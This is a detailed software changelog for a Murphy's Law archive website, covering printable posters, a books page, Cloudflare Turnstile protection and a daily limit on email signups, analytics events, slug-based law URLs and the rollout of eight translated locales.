  - Also: the new Pendo Track Events `law_corollary_submitted` and `law_corollary_submission_failed` (counts and flags only, never the text, name or address) must be registered in Pendo. The OpenAPI document describes `parent_id` and the 404. The SDK, CLI and MCP server do not send `parent_id` yet. An empty `backend/murphys-laws.db` that had been committed is removed and ignored. Bump: root 2.9.62, backend 2.3.164, web 3.7.46.
- A law stored with its submitter credit ("... Sent by John Hofstra.", as the local archive build keeps it; production keeps the credit in the attributions) still gets its poster link: the match ignores a trailing "Sent by ...". Bump: root 2.9.55, web 3.7.43.
- The router scrolls to the element a URL's fragment names (`/posters#poster-laws-print`) after it renders a page, instead of always scrolling to the top, so the new poster links land on their tile; the tile's scroll margin clears the sticky header at both its heights (81 px, and about 121 px at 600 px wide or less). A law that a poster sets as "Title: text" (The Least Credible Sentence in Conducting) now gets its poster link too, and a category's link says it is a poster of one law from the category. Bump: root 2.9.54, web 3.7.42.
- Poster cross-links: a category page that has a poster lists "Free printable poster" under "Explore nearby" (one link per category, to its single-law tile on `/posters`), and the page of a law that a single-law poster shows lists it too (39 laws, matched by their text, or "title: text", in `web/src/utils/poster-links.ts`; collection-only laws get no link). Each poster tile on `/posters` now has an `id` (`poster-<slug>`) to link to. Bump: root 2.9.53, web 3.7.41.
- The `/posters` page is rebuilt around the 73 print-ready posters from `posters-output/`, all free to download: 39 single-law and 34 collection posters in two sections with a jump link each, a preview (600 px WebP, made by `npm run posters` in `web/` into `web/public/posters/preview/`), the law, the category name, a "Download <name> poster (PNG)" button for the 7200 x 10800 px file (about 1.6 MB; the collection poster of a category is named "<name> laws collection"), a link to the category page, a "How to print" list and a use-and-credit note. The catalog (`web/src/data/poster-catalog.json`) is generated from `posters-output/` by `web/scripts/generate-poster-catalog.ts`; the print files are copied into `dist/posters/print/` by `web/scripts/copy-print-posters.ts` during `npm run build` (they stay out of `web/public/`, about 110 MB), and the service worker leaves `/posters/print/` and `/posters/preview/` to the network (neither precached nor cached at runtime, and no app-shell fallback). The development server serves `/posters/print/` from `posters-output/png/` (`web/scripts/dev-print-posters.ts`). The build fails if a catalog poster has no print file or preview; the catalog's category links use the site's current category slugs. The first four previews load at once, the rest lazily; tiles have a dark-theme style. The four dark SVG posters (`/posters/*.svg`) and their generator are removed. Bump: root 2.9.52, web 3.7.40.
- Print-ready posters for posterburner.com in `posters-output/`, generated outside the repository from the category files and committed: 39 single-law posters (one law set large under a two-line full-width title, one emoji as the illustration, `<slug>-print.png`/`.svg`) and 34 collection posters (8 laws in two columns, `<slug>-collection-print.png`/`.svg`), white background only, 7200 x 10800 px sRGB PNG plus an editable SVG that uses Work Sans (`svg/fonts/`). Categories with fewer than 8 laws, and three whose laws were too few after proofreading, get no collection poster. `collection-laws-used.json` lists the laws on each collection poster. Bump: root 2.9.50.
- A `/posters` page: four free printable posters of laws from the archive (A-series ratio SVG files in `web/public/posters/`, drawn by `renderPosterSvg` in `web/src/utils/posters.ts`; `npm run posters` in `web/` rewrites them and a test fails when they drift), each with a preview and a download link, and a "Posters on Amazon" section with the Associates disclosure and `rel="sponsored noopener"` links that is not rendered while `AMAZON_POSTERS` is empty (no poster ASIN has been verified yet; see `TODO.md`). The page is prerendered, in the sitemap and linked from the footer (English only, as the Books link is). The SVG has a `viewBox` and no fixed size, so a poster opened on its own scales to the page; a poster whose design changes needs a new slug, because nginx and the service worker cache the files for a year. Each poster also comes as a white, print-friendly `<slug>-print.svg` (the first download, since a full dark page uses a lot of ink and home printers leave white edges); the page says how to print an SVG. Bump: root 2.9.49 and 2.9.51, web 3.7.38 and 3.7.39.
- The two editions read from the Amazon links only (`009944545X`, "Murphy's Law: The Complete Collection", and `8183071112`, "Murphy's Complete") are removed from `/books`, which now lists four titles. Their title was never verified and they had no author, year, cover or review. Bump: root 2.9.48, web 3.7.37.
- A very short personal review under each verified book on `/books`: the `review` field of a book in `web/src/utils/books.ts`, shown as a `.book-review` paragraph between the author line and the Amazon link (escaped, omitted for a book without one). The Kindle edition's review is opinion only. The two editions read from the Amazon links only (`009944545X`, `8183071112`, title unverified) have no review, so an opinion that reads as firsthand does not sit above an affiliate link for a book nobody has checked; add one once `TODO.md` closes their verification. Bump: root 2.9.47, web 3.7.36.
- The signup endpoint accepts a body large enough for the longest Turnstile token it verifies. The body limit was 2,048 bytes in all, so a token near Cloudflare's 2,048-character maximum made the request fail with "Request body too large" before it was checked, and a visitor who had passed the challenge could not subscribe. The limit is now the token length plus 2,048 bytes for the address, form token, visitor id and JSON. Bump: root 2.9.44, backend 2.3.159.
- The site-wide daily limit on confirmation emails counts a signup that is being mailed only once it has passed the Turnstile check. Counting from the start would let junk requests that Turnstile refuses fill the limit and turn real visitors away with an hour's wait. The limit is checked before Turnstile is asked (so a flood past the limit costs no Cloudflare call) and again after it. Bump: root 2.9.43, backend 2.3.158.
- Review fixes for the Turnstile signup (PR 534). A press of Subscribe before the check finishes is now held ("Checking that you are a person...") and sent by itself when the check returns, for up to 20 seconds, instead of asking the visitor to press again. The site-wide daily limit has its own text on the form ("Signups are busy right now. Please try again later.") because the wait is an hour, not a minute. The limit also counts signups still being mailed (`dailyCapReached(now, pending)`), so a burst of overlapping requests can no longer all pass on the same count. Bump: root 2.9.42, backend 2.3.157, web 3.7.33.
- The two Turnstile keys reach production through the deploy. The deploy rewrites `backend/.env` from the repository secrets on every run (`rm -f .env`, then the list in `.github/workflows/deploy.yml`), so a key typed into the server's file by hand would be lost at the next deploy. `TURNSTILE_SITE_KEY` and `TURNSTILE_SECRET_KEY` are now two more lines of that list, read from repository secrets of the same names (documented in `shared/docs/GITHUB-SECRETS-SETUP.md`, with how to rotate the secret). Both are optional: unset, the lines are empty and Turnstile stays off. The deploy script is still about 17,400 characters, under the 18,000 warning length. Bump: root 2.9.41.
- A `/books` page (issue #442) with six Murphy's Law titles and Amazon affiliate links (`https://www.amazon.com/dp/<ASIN>?tag=murphyslawssi-20`, every link `rel="sponsored noopener"`, no prices or ratings), opening with the Associates disclosure line (worded "we earn", where Amazon's own text is "I earn") in a notice of its own. The tiles are flat, a cover beside the title, author, publisher and year (only where verified) and a format label, and each link shows the format in its visible label when the book has one ("View on Amazon (Kindle edition)"), and names its book and the new tab for screen readers. Covers come from Open Library by ISBN (lazy-loaded, fixed size, dropped by the app once it has loaded when Open Library has none, so the prerendered page can show a broken cover until then; `009944545X` and `8183071112` have no cover at all); the Kindle edition shows the print cover. The page is prerendered, in the sitemap and linked from the footer (English only for now: the link has no interface string yet). The privacy page names Open Library and the Amazon links in a new paragraph (the eight translations of `privacy.md` stay on the stale allowlist until 2027-01-05). nginx now answers `/murphy/murphy-book-store.html` with a 301 to `/books` instead of the 410, and the redirect test checks the target against the app's route definitions. The titles and ASINs are in `web/src/utils/books.ts`; `009944545X` and `8183071112` are read from the Amazon links only (title unverified). Bump: root 2.9.39, web 3.7.31, iOS and Android 1.2.20.
- Cloudflare Turnstile on the daily-email signup form, and a site-wide daily limit on confirmation emails. Production data from 2026-12-12 showed one scripted bot: 274 unconfirmed addresses and no confirmation since 2026-11-25, 10 to 34 signups a day spread evenly over all 24 hours (never more than one a minute, so the 5 a minute per-visitor limit never fired), about one in five addresses submitted twice, mostly web.de, outlook.com, aol.com and gmx.de mailboxes, so strangers were being mailed. The one-time form token only proves the caller waited 3 seconds, which a script that fetches one does. `TurnstileService` (`backend/src/services/turnstile.service.ts`) posts the form's `turnstile_token` to Cloudflare's siteverify (5 second timeout; the visitor's address is not sent) and answers `ok`, `missing`, `failed`, `unavailable` or `misconfigured` (Cloudflare says `invalid-input-secret` or `missing-input-secret`, which would refuse every visitor, so it is logged as an error that names `TURNSTILE_SECRET_KEY`). A token whose action is not `subscribe` is refused when Cloudflare reports an action (the test keys report none). It is on only when both `TURNSTILE_SITE_KEY` and `TURNSTILE_SECRET_KEY` are set (see `.env.example`), so this can be deployed before the keys exist and signups work as before; with only one set it stays off and the API logs a warning at startup. `GET /api/v1/subscriptions/token` also returns `turnstile_site_key` (null while off), so the keys live in one place and the web build needs no setting. A signup is checked in this order: trap field, email configured, form token, the daily limit, Turnstile, then the address, so a refused request never uses up an address's per-address limit and a Turnstile token is spent only by a request that reached it. A rejected or missing token answers 400, an unreachable Cloudflare or a wrong secret answers 503 (the check fails closed), and the form shows the server's text for both. The form loads Cloudflare's script only when it gets a site key (from whichever token fetch first brings one, so a failed first fetch recovers), draws the widget in `interaction-only` mode (most visitors never see it), sends its token, and asks for a new one after every try, since a token works once and lasts 5 minutes; a retry after a refused form token reuses it, because Turnstile had not been asked yet. Pressing Subscribe before the widget has a token posts nothing and says so; if the script is blocked or fails, the widget reports an error, or it cannot be reset, the form says the check could not run and to reload or allow `challenges.cloudflare.com`; a second press while the first is being handled is ignored. The live site sends no Content-Security-Policy, so no header change is needed; `backend/config/nginx-murphys-laws-enhanced.conf`, which has one and is not what is deployed, would need `https://challenges.cloudflare.com` in `script-src` and `frame-src` before anyone adopts it. The daily limit is `DAILY_CONFIRMATION_CAP` (100) confirmation emails in a rolling 24 hours, counted from the successful rows of `confirmation_sends` (a failed send mailed nobody, so a mail outage cannot lock signups for a day), answered with 429 and `Retry-After` (so it shows under "Rate Limited" in the daily report). It is a flood backstop for the sender's reputation and mail quota, not a bot filter: the bot above sends about 25 a day, so only Turnstile stops it, and a flood that fills the limit also blocks real signups until the window moves on. The daily report's signup section now says "Refused (400: bad token, check, email or body)" and "Failed (502/503: email or Turnstile unavailable)", and its assessment names the two keys. Requests that pass the limit check while others wait on Cloudflare can overshoot it by the number in flight, so it is a soft limit. Bump: root 2.9.40, backend 2.3.156, web 3.7.32.
- A related law's link on a law page now opens the law in the app instead of loading the whole page again, and every open of a related law (from its link or a click on its card) sends a new Pendo Track Event, `related_law_opened`, with `law_id`, `source_law_id`, `position` (its place in the related laws list), `open_method` (`title_link` or `card_click`) and `page_path`, next to the existing `law.related_click` metric, which still counts only clicks on the card, not on its title link. `source_law_id` is the numeric id of the law being read, even when its address uses the slug. A click with a modifier key or a middle click still opens the link in a new tab. The event name must be registered in Pendo before it shows up there. Bump: root 2.9.25, web 3.7.20. The initial JavaScript budget in `scripts/check-web-budgets.mjs` goes from 470 KB to 480 KB, since the entry bundle was at its limit and this change adds about 0.5 KB to it (issue 520 tracks shrinking the bundle).
- Three images of the retired `/murphy/about.html` page are served again under `/img/`: `trophy_smwh.gif` (the Cool Site of the Day badge), `webshots_ywop_140x59.gif` (the Webshots logo) and `murphys_law_site_screenshot.gif` (a screenshot of the old site). A crawler that follows the page's 301 and then asks for its images got a 404 on each, twice a week in the daily report; no page of this site uses them. A test pins the files and their sizes. Bump: root 2.9.23, web 3.7.18.
- A search box on the Law Not Found state. A visitor who follows an outdated or mistyped law link can search the archive right there instead of starting over from the header. The box starts with the words of the address they followed (`/law/anything-that-can-go-wrong` gives "anything that can go wrong"; an id gives an empty box), offers the same suggestions as the header search, opens a picked law directly, and sends a submitted search to Browse, which reports it as `search_surface: law_not_found` and scrolls to the results like a header or home search. The load failure state has no search box, since the law may still exist there. `SearchAutocomplete` takes an optional `listboxId` so this second suggestion list on the page has its own id. Bump: root 2.9.18, web 3.7.14.
- A confirmed daily email subscription is recorded in Novus. The confirmation page is rendered by the server with no analytics script, so the backend sends the `email_subscription_confirmed` Track Event itself (`backend/src/services/novus-track.service.ts`), and the funnel from Subscribe to a confirmed subscription can count the visitors who finish it. The signup form sends the browser's random Novus visitor id with the address only when the visitor allowed analytics on the canonical host (`getConsentedVisitorId`). Migration 031 keeps it in `email_subscriptions.visitor_id` while the address is pending, and it is cleared when the address confirms, unsubscribes or is suppressed, so a subscription keeps no link to an analytics visitor. Sending is off until `NOVUS_TRACK_EVENT_SECRET` (the Track Event shared secret) is set. A failure while keeping or reading the visitor id is logged and never stops the confirmation email or the confirmation page. The English privacy policy now describes this (the daily email section and the Pendo paragraph); the eight translations follow (see `TODO.md`). Bump: root 2.9.17, backend 2.3.149, web 3.7.13.
- The Law Not Found state of a law page suggests up to 3 laws under its actions, so a visitor who follows a broken law link has a law to read on the spot instead of a dead end. The suggestions are the closest matches (sorted by relevance, not score) for the words in the missing law's address (`/law/<slug>`), or the top-voted laws, as on the general 404 page, when the address is a numeric ID or the search finds nothing. They use the 404 page's own cards (`renderNotFoundLaws`), load once per view (a Try Again that finds the law still missing shows them again without a new request) and stay hidden if the API fails. The load-error state (a server error, a timeout, a network failure) is unchanged. Bump: root 2.9.16, web 3.7.12.
- An end-of-article next step on `/murphys-law-vs-sods-law`. An article's archive entry can now set an optional `endLink`, which renders as one primary button in its own card (`nav.article-end-link`, labelled "Next step") right after the article card and before the featured laws, in both the app and the static page. The comparison page points readers to "Read the origin story" (`/origin-story`). Clicks are reported with the existing `article_cta_clicked` event and the new position `end_of_article`. Other articles are unchanged. The article's closing paragraph also links the origin story as plain text; the card is the tracked path to it. Bump: root 2.9.15, web 3.7.11.
- The home page daily email form now sends Pendo Track Events: `email_signup_requested` (`surface`) when the server accepts an address and sends the confirmation email, and `email_signup_failed` (`surface`, `error_type` from `getRequestErrorType`) when the request fails. They sit next to the existing `subscribe.email` Sentry and Google Analytics events, so a Pendo funnel can count visitors who sent a signup request, not only those who clicked Subscribe. Both are new Track Event names for Pendo to pick up. Bump: root 2.9.9, web 3.7.5.
- The law page's `law_not_found` and `law_load_failed` events now carry a `referrer_path` next to `referrer_domain`, so a broken link to a missing law can be traced to the page that holds it. For in-app navigation it is the path of the page the app showed before (the router now remembers it, `getPreviousPagePath()` in `web/src/router.ts`), where `referrer_domain` only said `internal`. For a landing page view it is the path of the referrer. The query string is left out, since it can hold search text, and the property is omitted when the path can't be told (a direct visit, a Back or Forward step, or an unreadable referrer). The referrer is read when the law view is created, so a failure that arrives after the visitor moved on still reports the page that held the link. Bump: root 2.9.11, web 3.7.7.
- Native-reader corrections to the interface strings (issue #451, issue #453 item 4). The translation service's native readers returned their review on 2026-12-04 for the language-suggestion banner, the language menu label, the two language-hub group headings and the `/examples` description in all eight locales; everything they marked OK is unchanged. Changed: zh `suggest.message_page` ("这个页面也有简体中文版。") and `suggest.message_hub` ("…不过定律本身还是英文。"); id `suggest.action` ("Baca dalam bahasa Indonesia") and `suggest.dismiss` ("Tutup saran bahasa"); fr `language.menu_button` ("Langue : {language}", with a space before the colon as in the French `/examples` description) and `suggest.dismiss` ("Fermer la suggestion"); ja `suggest.dismiss` ("言語案内を閉じる", so the close button's accessible name says what it closes); ru `suggest.dismiss` ("Закрыть подсказку") and `suggest.region_label` ("Подсказка о языке"). es, pt and de needed no change; the hub headings are unchanged in all eight, and the Portuguese wording is neutral for European and Brazilian readers. The reviewer suggested trimming the Indonesian `/examples` description from 122 characters; it is 118, within the 120 target, so it is unchanged. The `chrome.sources.json` hashes record the English text, which did not change. The matching TODO items are closed, and the language-suggestion e2e fixture carries the new Chinese text. Bump: root 2.9.3, web 3.7.2.
- A language suggestion on English pages (issue #451, phase 3b). A visitor whose browser prefers one of the eight live languages sees a small dismissible card under the header offering the same page in that language or, when that page has no translation there, the language's hub. It only suggests: nothing redirects, and the static HTML does not change. The card is added by script after load, scrolls away with the page and is announced politely; its five strings (`suggest.message_page`, `suggest.message_hub`, `suggest.action`, `suggest.dismiss`, `suggest.region_label`) are in `chrome.en.json` and the eight `chrome.json` files, and the build writes the live ones to `dist/locale-suggest.json`, which the app fetches only for a visitor who would see the card. The first language in `navigator.languages` that maps to a live language wins (`pt-*` is pt; only Simplified Chinese, zh-CN, zh-SG and zh-Hans, is zh, any other zh is skipped and the scan continues; English is skipped). An explicit choice (the language menu, the footer switcher or the card's link; `murphys-law-locale`) and a closed card (`murphys-law-locale-suggest-dismissed`, the language code) stop it for that language. It never shows to a crawler or a headless browser, nor while a page is only being prerendered, nor while any header menu (main menu, download or language) is open, and never with or after another notice in the same page view, so a first-time visitor, who sees the cookie bar, gets it on a later page view once the bar has been answered. The eight translations of the five strings were written without the translation service and wait for a native reader (see the pull request). Bump: root 2.9.0, web 3.7.0.
- IndexNow: after each production deploy, the new and changed pages are sent to Bing, Yandex, Seznam, Naver and the other IndexNow engines (Google does not take part). `web/scripts/indexnow.ts` compares the live `sitemap.xml`, saved by the deploy before it is replaced, with the new build's and sends the URLs that are new or whose `lastmod` changed (laws, categories, hubs, content pages and the eight locale versions), only for `https://murphys-laws.com`, deduplicated, in requests of at most 10,000 URLs, one retry on a 429. With no previous sitemap only the 50 newest URLs are sent; `--dry-run` prints the list and `--all` resubmits a whole sitemap on purpose. The key is the single constant in `web/scripts/indexnow-key.ts` and the key file is `web/public/<key>.txt`. Two `continue-on-error` steps in `deploy.yml` run it, so a failure never fails a deploy, and the result is in the job summary. The deploy-workflow guard test (`scripts/deploy-workflow.test.ts`) now allows this one step, and nothing else, to run after a failed step. See `shared/docs/DEPLOYMENT.md`.
- A short definition for the head search terms (issue #453, item 2). `/murphys-law-vs-sods-law` now opens with a two-sentence, link-free definition under its h1 ("Sod's Law is the British saying that if something can go wrong, it probably will, usually at the worst possible moment. Murphy's Law is the related saying that anything that can go wrong will go wrong."), which the page renders as its lead paragraph, and the home page's Search the Archive card (one string for the prerender and the app) now opens with a definition of Murphy's Law and Sod's Law and a separate link to the explainer, in place of its old marketing sentence, so the search field sits no lower than before. No structured data is added: Google's AI features guide says no special markup is needed, the FAQ rich result no longer appears in Search and DefinedTerm is not a supported feature. The English edit makes the eight translations of `murphys-law-vs-sods-law` stale, so they are listed in `stale-allowlist.json` (dated 2026-12-03; `check:translations` fails from 2027-01-02) and keep serving their current text until the two new sentences are translated and re-imported. Bumps: root 2.8.9, web 3.6.6, iOS and Android 1.2.18 (build 34 / code 25), page metadata 1.1.0.
- Every email, push, feed, embed, CLI and MCP link names a law by its slug; the Android share link is the one exception, see TODO.md (issue 462, step 4, the last one: links we generate now point at the address a law has for good, so no reader or crawler is sent through the `/law/<id>` redirect). The Law of the Day email and the thank-you email (the law and each corollary) link `/law/<slug>`, the daily push notification opens `/law/<slug>`, the embed card's canonical and "Read more" links and the RSS and Atom item links use it (the thank-you email now gets the slug because the admin law rows carry `slug`), and the CLI and MCP `Source:` line shows it. A law with no slug yet is linked at its id everywhere through `lawPath`. The RSS `<guid>` (`law-<id>`) and the Atom entry `<id>` (`https://murphys-laws.com/law/<id>`) are unchanged byte for byte, so feed readers do not show old items again, and the feed item link no longer uses the old `/#/law:<id>` hash form. `scripts/review-laws.ts` assigns the permanent slug at the moment it publishes a law (and to any other published law still without one), so a law published with it does not wait for the next migrate, and a failed assignment is reported and does not end the review session. Emails and notifications already sent keep working through the 301. The Android app still shares `/law/<id>` links, which the redirect resolves. Bump: root 2.8.4, backend 2.3.144, cli 0.2.2, mcp 1.3.2.
- The language hub (`/es` and the other seven) is redesigned. The intro was said twice, in the header (`lead`) and again in a `small` paragraph in the card; the hub now says it once, in the header, and the `notice.laws_in_english` line stays on the translated articles only. The bulleted list of links becomes a grid of the design system's `category-card--rich` tiles (title, the page's one-line `description` from its front matter, an arrow), one link per tile, with the existing hover, keyboard-focus and dark-mode states, a single column at 320px, no card inside a card, and an arrow that points, and nudges on hover, toward the end of the line in a right-to-left language; tile titles are h3 under the section's h2. The guides and examples come first, in the order of the site, then the About, Contact, Privacy and Terms pages. The English archive link is a 44px outline button. No new interface string. Bump: root 2.8.5, web 3.6.3.
- Law pages move to `/law/<slug>` (issue 462, step 3: the flip). The canonical URL, `og:url`, structured data, breadcrumbs, sitemap, image sitemap and every internal link (law cards, law of the day, featured laws, corollaries, the submit confirmation, the 404 suggestions, the static law list pages and the markdown content pages in all locales) now name a law by its permanent slug, and the static site writes `dist/law/<slug>/index.html`. `/law/<id>` (also zero-padded, with a trailing slash, with a differently cased slug) answers a permanent 301 to `/law/<slug>` from the backend (one hop for every id form), keeping the query string, with `Cache-Control: public, max-age=86400`; nginx sends `^/law/\d+/?$` straight to the backend with no static fallback so a stale prerendered id page can never answer 200, and an unknown id or slug is still a real 404. A law with no slug yet (published by hand, waiting for the next migrate) stays at `/law/<id>` through `lawPath`. The open law view replaces the address with the slug URL, keeping the query and hash. The build fails if any built page still links to a slugged law by its id, `seo-audit` accepts slug links, and `smoke-production.mjs` checks a slug page, the id redirect with and without a query, and an unknown slug. The OG image, oEmbed, embed, `/api/v1/laws/<id>` and voting still accept the id. A HEAD request is now answered by the GET route of the backend, so link checkers see the 301. No schema change or data backfill. Bump: root 2.8.3, backend 2.3.143, web 3.6.2.
- `slug` on every read of a law, and one rule for a law page's address (issue 462, step 2 of moving law pages from `/law/<id>` to `/law/<slug>`; no URL, canonical, sitemap, redirect, email or feed changes). The random law, the related laws, the suggestions, the duplicate candidates and the corollaries of a law (the `corollary_of` parent and the `corollaries` list) now carry the law's permanent `slug` (the law list, one law and the law of the day already did), and the OpenAPI `Law` and suggestion schemas say so. `shared/modules/law-path.ts` adds `lawPath({ id, slug })`: `/law/<slug>` for a law that has one and `/law/<id>` for one that has none (a law published by hand waits for the next migrate, and a favorite saved in a reader's browser before slugs existed has none), which the later steps use everywhere a law page is linked. The SDK `Law` type documents it. Bump: root 2.8.2, backend 2.3.142, sdk 0.2.8.
- The eight locales go live (issue #451). A native speaker read every page of each language and approved it, and the reader is recorded beside the service: `translated_by` and `reviewed_by: babelcraft` stay, and each page gains `native_reviewed_by` (de Petrus, zh 安得烈, es Santiago, id Yohanes, pt Filipe, fr Barthélemy, ja トマス, ru Матфей) and `native_reviewed_on: 2026-12-03`. Both fields are optional in the front matter (`shared/i18n/front-matter.ts`) and `check:translations` requires them, as a YYYY-MM-DD date for the second, on every page of a live locale; a page of a live locale without them is built `noindex` ("native review pending"), out of the sitemap, the hreflang cluster and the switcher. `shared/i18n/locales.ts` sets zh, es, id, pt, fr, ja, ru and de to `live`, so their reviewed pages are indexable, in the sitemap and in the hreflang cluster, and the locales are in the language switcher. Bump: root 2.8.0, web 3.6.0.
- A language menu in the site header (issue #451), between the download button and the theme toggle: an icon-only globe button, styled like the theme toggle, named "Language: <current language>" (new interface string `language.menu_button`, added to the eight locales as each language's existing "Language" word plus the language name, for a native reader to confirm), that opens a list of real links to English and every live language. Each link goes to the same page in that language, or to that language's hub when the page has no translation there, with its own `lang` and `hreflang`; the current language is marked by `aria-current`, a tint, a bar, bold text and a check mark, hover and keyboard focus look different from it, and the list works with Enter, Space, Tab, the arrow keys, Home, End and Escape. Only one header popup (main menu, download, language) is open at a time. It reads the same locale manifest and uses the same page matching as the footer switcher (which stays; `switcherLinks` gained a `hubFallback` option the menu uses), remembers a choice in `localStorage` as before and never redirects by browser language. The eight locales are live, so the menu is visible on every page. Bumps: root 2.8.0 to 2.8.1, web 3.6.0 to 3.6.1.
- The translated pages and interface strings of the batch (issue #451, phase 4) are imported: 19 pages and the 42 interface strings in each of zh, es, id, pt, fr, ja, ru and de under `shared/content-i18n/<code>/`, from the eight XLIFF files the translation service returned (614 units each, none refused, none stale, headers and tags unchanged). Every page is recorded as `translated_by: translation service`, `reviewed_by: babelcraft` (the service's own QA) and `reviewed_on: 2026-12-03`. Every locale is still `draft`, so nothing is indexable or in the sitemap until a locale is flipped to `live`. The text was changed only to satisfy the markdown lint: 55 em dashes became hyphens (47 in Russian, one of them in a page description; one in the `about` page of each of es, fr, id, pt and ja; a doubled dash in the Chinese one; one in the Japanese `why-murphys-law-feels-true` heading), the period after the closing quote of the Spanish and Russian `origin-story` quote headings was dropped (headings need none), and the French cookie names in `privacy` use straight quotes as in the English. A re-import overwrites those edits. Bump: root 2.7.0, web 3.5.0.
- English text frozen for the translation batch (issue #451, phase 4, part A). Two punctuation errors in `why-murphys-law-feels-true` are fixed (a missing dash in "out to get you - it's a reminder" and the missing commas around "*if unconsciously*"; page version 1.0.1), the Sod's Law glossary context now says what "Sod" means in the name (British slang, not the turf, never softened) instead of waiting for a reviewer, and the XLIFF import writes front matter through the shared `serializeFrontMatter` of `shared/i18n/front-matter.ts` instead of a private copy of its quoting rule, so import and `check:translations` agree; the shared rule now also quotes a value with a space before `#` or a trailing colon, the cases the private copy covered. `quoteIfNeeded` is exported and tested there. Bumps: root 2.6.354, web 3.4.192.
- Interface text, language hubs, a language switcher and SEO strings are translatable (phase 3 of issue #451), with no translation yet and no locale live. `shared/content-i18n/chrome.en.json` is the one English catalog of the interface strings (navigation, search, theme labels, footer, the page-title pattern, the translated-page notices and the language hub text; 42 keys), read through `t()` in `web/src/utils/i18n.ts`, `data-i18n` attributes in the header and footer templates, and `web/scripts/ssg.ts`; lookup falls back key by key to English so a missing string never renders blank, and the English page is unchanged. A locale's strings reach the page only through the build (an inlined `chrome-strings` script on its translated pages), so no catalog is in the app bundle. The footer shows a language switcher (a labelled list of links with `lang` and `hreflang`, the current language marked with `aria-current`, 44px targets, design tokens only) on a page that has a translation: it links to the real URL of the page in each live locale that has it and to the English page, never lists a draft locale, only ever links to same-site paths of plain URL characters, remembers an explicit click in `localStorage` (in a try/catch) and never redirects by `Accept-Language` or IP. The build inlines which live locales have which page and fails when a link target is not in `dist`. Each locale with a built translation gets a hub page `/<code>` listing its pages (noindex and out of the sitemap until the locale is live and a page is indexable, no hreflang cluster), and translated pages carry a notice that the laws stay in English (privacy and terms also say the English text is the legal text). Page titles use the locale's own title pattern. The XLIFF export includes the catalog, the import writes `<code>/chrome.json` in the canonical form (an English round trip reproduces `chrome.en.json` byte for byte) plus `<code>/chrome.sources.json`, which records the hash of the English text of each string, so an English edit makes just that string stale; the build leaves a stale string out (English is shown) unless the locale's chrome is allowlisted, and `npm run check:translations` reports missing, extra, stale and placeholder-changing strings, a string with `<` or `>`, and a live locale without strings, like a stale page. A Playwright check covers the switcher with a fixture locale: the real alternate URL, keyboard use, and no redirect whatever the browser language and the remembered choice. Hardening: slugs such as `constructor` or `__proto__` no longer break the switcher, damaged inlined data is reported in the console instead of silently dropping the switcher or the strings, the build fails when a live locale's `chrome.json` is unreadable, a switcher link that is not a same-site path or a locale missing from the manifest, or a template with no `</head>`; the import refuses translations that change `{placeholders}`, removes a stale `chrome.sources.json` and the CLI exits non-zero when chrome strings come back without `chrome.en.json`; `check:translations` also reports unchecked chrome strings, orphan sidecars and chrome files in unknown locale directories. The switcher offers only live locales and only indexable pages (a page awaiting review stays at its own URL, noindex, and is not linked), shows nothing when fewer than two safe links remain, and the build checks that every generated page carries the switcher data once; a string missing from a draft locale's catalog no longer fails `check:translations` (only a live locale's does), and a stray `.` or `..` path segment in a link is refused (the check also runs where the link is written to the page, which also strips HTML meta-characters). Left for a follow-up: the interface text of the home, browse, category and calculator views, search suggestions, the 404 page, breadcrumbs and the footer licence sentence. Bump: root 2.6.353, web 3.4.191.
- Plumbing for translated pages (phase 1 of issue 451), with no translated text yet. `shared/i18n/locales.ts` is the one list of locales (code, native name, `<html lang>`, `og:locale`, hreflang code, `draft` or `live`): zh (`zh-Hans`), es, id, pt, fr, ja, ru and de, all `draft`; the router, the build, the sitemap and hreflang builders and the translation check read it and nothing else names a locale, so adding a language is one entry plus a content directory, and a test runs fixture locales through the whole pipeline. Translations live in `shared/content-i18n/<code>/<file>.md` (outside `shared/content`, which the apps copy) with one front matter schema (`locale`, `slug`, `source_file`, `source_hash`, `source_version`, `translated_by`, `reviewed_by`, `reviewed_on`, `title`, `description`; see its README) and one hash function, `hashSourceText`, that ignores whitespace, link URLs and the `{{ARCHIVE_SIZE}}` value, exported for the XLIFF tooling. `web/scripts/ssg.ts` renders `dist/<code>/<slug>/index.html` with its own `<html lang>`, `og:locale`, canonical, `og:url` and `twitter:url`; a page of a `draft` locale, or whose `reviewed_by` is `pending`, builds with `noindex`, no sitemap entry and no hreflang anywhere; every other English page keeps its en and x-default pair, and a page with indexable translations carries `en`, each translation and `x-default`, on every member of the cluster. The sitemap declares `xmlns:xhtml` and lists each translation with its own lastmod and `xhtml:link` alternates. The build fails if an hreflang target is missing from dist, a cluster is not reciprocal, a translation is not its own canonical, the sitemap alternates do not match files, or a noindex page is in the sitemap. A stale translation (its English source changed) is withdrawn by the build (not built at all, so it is a 404 and out of the sitemap and hreflang; every skipped or withdrawn file is logged) unless `shared/content-i18n/stale-allowlist.json` lists it. `npm run check:translations` (in `ci:web` and the pre-commit hook) checks the front matter, the locale, the source hash, leftover `{{...}}` placeholders and internal links, and fails an allowlist entry older than 30 days. The router recognises a locale prefix from the list and keeps the prerendered page; nginx needs no locale rule (`try_files` serves the prerendered page) and now answers its 403 for a directory without an index, such as a bare `/es/`, as a real 404 until a hub exists. The client no longer rewrites the hreflang links of a translation cluster, resets `<html lang>` and `og:locale` when the app leaves a translated page, and reloads a translated page reached by Back or Forward from the server once (only the build's own `data-locale-page` wrapper counts as a translated page, so the dev server, the offline fallback and the 404 page never pass for one). Typography: `:lang(zh-Hans)`, `:lang(ja)` and `:lang(ru)` extend `--font-sans` with system fonts for those scripts (no font download), and Chinese and Japanese get `line-break: strict` and `overflow-wrap: anywhere`. Bumps: root 2.6.350, web 3.4.190.
